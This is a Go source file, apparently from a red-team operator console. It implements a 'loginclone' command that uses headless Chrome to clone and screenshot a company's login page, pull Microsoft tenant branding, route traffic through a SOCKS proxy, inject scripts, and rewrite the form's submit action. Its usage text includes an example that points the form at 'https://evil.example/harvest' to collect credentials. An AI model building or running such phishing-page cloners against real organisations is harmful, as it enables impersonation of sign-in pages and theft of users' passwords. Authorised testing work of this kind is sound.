package main

// REPL command handler for loginclone — controller-local login page scraper,
// cloner and screenshotter. Drives headless Chrome from the operator host.

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/loginclone"
	"internal/sync-mesh/pkg/tui"
)

func runLoginClone(args []string) {
	if len(args) == 0 {
		printLoginCloneUsage()
		return
	}

	var (
		company      string
		targetURL    string
		tenantID     string
		outDir       string
		fullPage     bool
		injectAction string
		injectScript string
		branded      bool
	)

	// Parse flags from args.
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "--company", "-c":
			if i+1 < len(args) {
				i++
				company = args[i]
			}
		case "--url", "-u":
			if i+1 < len(args) {
				i++
				targetURL = args[i]
			}
		case "--tenant", "-t":
			if i+1 < len(args) {
				i++
				tenantID = args[i]
			}
		case "--out", "-o":
			if i+1 < len(args) {
				i++
				outDir = args[i]
			}
		case "--full-page", "--full":
			fullPage = true
		case "--inject-action":
			if i+1 < len(args) {
				i++
				injectAction = args[i]
			}
		case "--inject-script":
			if i+1 < len(args) {
				i++
				injectScript = args[i]
			}
		case "--branded":
			branded = true
		case "gaps":
			fmt.Println(tui.Section("Login Clone — Rest Gaps"))
			fmt.Println()
			for _, g := range loginclone.RestGaps() {
				fmt.Printf("  %s▸%s %s\n", tui.Yellow, tui.Reset, g)
			}
			fmt.Println()
			return
		default:
			// Positional: treat first non-flag as company name.
			if !strings.HasPrefix(args[i], "-") && company == "" && targetURL == "" && tenantID == "" {
				if strings.HasPrefix(args[i], "https://") || strings.HasPrefix(args[i], "http://") {
					targetURL = args[i]
				} else if isUUID(args[i]) {
					tenantID = args[i]
				} else {
					company = args[i]
				}
			}
		}
	}

	if company == "" && targetURL == "" && tenantID == "" {
		fmt.Println(tui.Warn("One of --company, --url, or --tenant is required."))
		printLoginCloneUsage()
		return
	}

	// Engagement gate.
	s := getStore()
	if s == nil {
		fmt.Println(tui.Warn("No active engagement. Start one with " + tui.Cmd("eng new <name>") + tui.Yellow + " first."))
		return
	}

	// SOCKS proxy.
	socksAddr := ""
	mu.RLock()
	port := socksActivePort
	mu.RUnlock()
	if port != "" {
		socksAddr = "127.0.0.1:" + port
	}

	// Resolve inject script from file.
	var scriptContent string
	if injectScript != "" {
		data, err := os.ReadFile(injectScript)
		if err != nil {
			fmt.Printf("  %s✗%s could not read script %s: %v\n", tui.Red, tui.Reset, injectScript, err)
			return
		}
		scriptContent = string(data)
	}

	// Default output dir.
	if outDir == "" {
		slug := company
		if slug == "" && tenantID != "" {
			slug = tenantID[:8]
		}
		if slug == "" {
			slug = "loginclone"
		}
		outDir = filepath.Join(os.TempDir(), slug+"-clone")
	}

	opts := loginclone.Options{
		Company:      company,
		TargetURL:    targetURL,
		TenantID:     tenantID,
		OutputDir:    outDir,
		FullPage:     fullPage,
		InjectAction: injectAction,
		InjectScript: scriptContent,
		SocksAddr:    socksAddr,
		ChromeBin:    witnessChrome(),
		Timeout:      90 * time.Second,
		SettleTime:   4 * time.Second,
	}

	target := company
	if target == "" {
		target = targetURL
	}
	if target == "" {
		target = tenantID
	}

	fmt.Printf("\n  %s🦝 Login Clone%s  target: %s%s%s\n", tui.BrightCyan, tui.Reset, tui.White, target, tui.Reset)
	fmt.Printf("  %sDriving headless Chrome…%s\n\n", tui.Gray, tui.Reset)

	ctx, cancel := context.WithTimeout(context.Background(), opts.Timeout)
	defer cancel()

	if branded {
		res, err := loginclone.CloneBranded(ctx, loginclone.BrandedCloneOptions{
			Options: opts,
		})
		if err != nil {
			fmt.Printf("  %s✗%s %v\n\n", tui.Red, tui.Reset, err)
			return
		}
		printCloneResult(&res.Result)
		if res.DetectedBrand != "" {
			fmt.Printf("  %s🏷  Brand:%s  %s\n", tui.Cyan, tui.Reset, res.DetectedBrand)
		}
		if res.TenantBranding != nil {
			printTenantBranding(res.TenantBranding)
		}
		fmt.Println()
	} else {
		res, err := loginclone.Clone(ctx, opts)
		if err != nil {
			fmt.Printf("  %s✗%s %v\n\n", tui.Red, tui.Reset, err)
			return
		}
		printCloneResult(res)
		fmt.Println()
	}

	// Audit.
	if auditLog != nil {
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()
		auditLog.Log(audit.EventExternalTool, peer, "loginclone: "+target, "repl")
	}
}

func printCloneResult(res *loginclone.Result) {
	fmt.Printf("  %sTarget:%s    %s\n", tui.Gray, tui.Reset, res.TargetURL)
	fmt.Printf("  %sFinal:%s     %s\n", tui.Gray, tui.Reset, res.FinalURL)
	fmt.Printf("  %sTitle:%s     %s%s%s\n", tui.Gray, tui.Reset, tui.White, res.PageTitle, tui.Reset)
	fmt.Printf("  %sDiscovery:%s %s\n", tui.Gray, tui.Reset, res.Discovery)
	fmt.Println()

	if len(res.FormFields) > 0 {
		fmt.Printf("  %sForm fields:%s\n", tui.Gray, tui.Reset)
		for _, f := range res.FormFields {
			if f.Type == "hidden" {
				continue // skip hidden for readability
			}
			label := f.Name
			if label == "" {
				label = f.ID
			}
			fmt.Printf("    %s•%s %-24s %stype=%s%s", tui.Cyan, tui.Reset, label, tui.Dim, f.Type, tui.Reset)
			if f.Placeholder != "" {
				fmt.Printf("  %s(%s)%s", tui.Gray, f.Placeholder, tui.Reset)
			}
			fmt.Println()
		}
		fmt.Println()
	}

	if res.ClonePath != "" {
		fmt.Printf("  %s📄 Clone:%s      %s\n", tui.Green, tui.Reset, res.ClonePath)
	}
	if res.ScreenshotPath != "" {
		fmt.Printf("  %s📸 Screenshot:%s %s\n", tui.Green, tui.Reset, res.ScreenshotPath)
	}

	if len(res.Warnings) > 0 {
		fmt.Println()
		for _, w := range res.Warnings {
			fmt.Printf("  %s⚠%s  %s\n", tui.Yellow, tui.Reset, w)
		}
	}
}

func printTenantBranding(b *loginclone.TenantBranding) {
	fmt.Printf("  %s🎨 Tenant Branding:%s\n", tui.Cyan, tui.Reset)
	if b.CompanyName != "" {
		fmt.Printf("     Company:    %s\n", b.CompanyName)
	}
	if b.LogoURL != "" {
		fmt.Printf("     Logo:       %s\n", b.LogoURL)
	}
	if b.BackgroundURL != "" {
		fmt.Printf("     Background: %s\n", b.BackgroundURL)
	}
	if b.UsernameHint != "" {
		fmt.Printf("     Hint:       %s\n", b.UsernameHint)
	}
}

func isUUID(s string) bool {
	// 8-4-4-4-12 hex pattern.
	if len(s) != 36 {
		return false
	}
	for i, c := range s {
		if i == 8 || i == 13 || i == 18 || i == 23 {
			if c != '-' {
				return false
			}
		} else if !((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')) {
			return false
		}
	}
	return true
}

func printLoginCloneUsage() {
	fmt.Println()
	fmt.Printf("  %sUsage:%s loginclone <company | URL | tenant-GUID> [flags]\n\n", tui.BrightCyan, tui.Reset)
	fmt.Printf("  %sExamples:%s\n", tui.Gray, tui.Reset)
	fmt.Printf("    loginclone mycompany\n")
	fmt.Printf("    loginclone --company mycompany\n")
	fmt.Printf("    loginclone --url https://login.microsoftonline.com/companyname.com\n")
	fmt.Printf("    loginclone --tenant 0468bc4a-134c-4fb0-b843-a2a3d583e919\n")
	fmt.Printf("    loginclone mycompany --inject-action https://evil.example/harvest\n")
	fmt.Printf("    loginclone mycompany --branded --full-page\n")
	fmt.Printf("    loginclone gaps                    %s# honest rest-gaps%s\n", tui.Gray, tui.Reset)
	fmt.Println()

	_ = json.Marshal // keep import alive
}
